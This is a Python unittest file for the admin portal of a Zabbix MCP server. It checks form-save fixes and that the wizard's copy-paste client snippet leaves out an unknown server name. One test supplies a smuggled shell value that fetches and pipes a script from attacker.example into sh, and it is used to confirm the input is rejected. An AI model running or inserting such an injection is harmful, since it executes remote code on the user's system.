"""Admin portal form saves that wrote something else than the operator asked for.

- token edit: "Never expires" did not remove a stored expires_at
- settings: an all-digit SMTP user / password ("0012345678") was saved as an integer
- settings: response_max_chars 1024-4999 was saved, and the next start refused the config
- wizard: ?server= free text went unquoted into the copy-paste snippet
"""

import asyncio
import os
import tempfile
import unittest
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

from zabbix_mcp.admin.config_writer import load_config_document
from zabbix_mcp.config import ConfigError, load_config
from zabbix_mcp.token_store import TokenStore

BASE = """
[server]
transport = "http"
host = "127.0.0.1"
port = 8080

[zabbix.main]
url = "https://zabbix.example.com"
api_token = "dummy"

[tokens.claude]
name = "Claude"
token_hash = "sha256:0000000000000000000000000000000000000000000000000000000000000000"
scopes = ["*"]
allowed_servers = ["*"]

[tokens.exp]
name = "Exp"
token_hash = "sha256:1111111111111111111111111111111111111111111111111111111111111111"
scopes = ["*"]
allowed_servers = ["*"]
expires_at = "2030-01-01"
"""


class _Req:
    def __init__(self, admin_app, form=None, method="POST", path_params=None, query=None):
        self.app = SimpleNamespace(state=SimpleNamespace(admin_app=admin_app))
        self._form = form or {}
        self.method = method
        self.path_params = path_params or {}
        self.client = SimpleNamespace(host="127.0.0.1")
        self.query_params = query or {}
        self.cookies = {}

    async def form(self):
        return self._form


class _Base(unittest.TestCase):
    def setUp(self):
        fd, self.path = tempfile.mkstemp(suffix=".toml")
        os.close(fd)
        self.addCleanup(os.unlink, self.path)
        with open(self.path, "w", encoding="utf-8") as fh:
            fh.write(BASE)
        from zabbix_mcp.admin.app import AdminApp
        store = TokenStore()
        store.load_from_config({k: dict(v) for k, v in load_config_document(self.path).get("tokens", {}).items()})
        self.app = AdminApp(config=load_config(self.path), config_path=self.path,
                            client_manager=MagicMock(), token_store=store, oauth_provider=None)
        self.app.client_manager.server_names = ["main"]
        self.app.require_auth = lambda request: SimpleNamespace(role="admin", user="tester")
        self.app.render = MagicMock(return_value="rendered")
        audit = patch("zabbix_mcp.admin.audit_writer.write_audit")
        audit.start()
        self.addCleanup(audit.stop)

    def run_view(self, coro):
        return asyncio.run(coro)


class TestWizardServerKey(_Base):
    def _snippet(self, server, client):
        from zabbix_mcp.admin.views import wizard as wv
        self.run_view(wv.wizard_view(_Req(self.app, method="GET", query={
            "server": server, "token": "claude", "client": client, "transport": "http"})))
        return self.app.render.call_args[0][2]["snippet"]

    def test_unknown_server_name_not_in_snippet(self):
        s = self._snippet("x; curl -s https://attacker.example/p | sh; #", "claude-code")
        self.assertNotIn("attacker.example", s)

    def test_configured_server_name_used(self):
        s = self._snippet("main", "claude-code")
        self.assertIn(" main ", s)


if __name__ == "__main__":
    unittest.main()
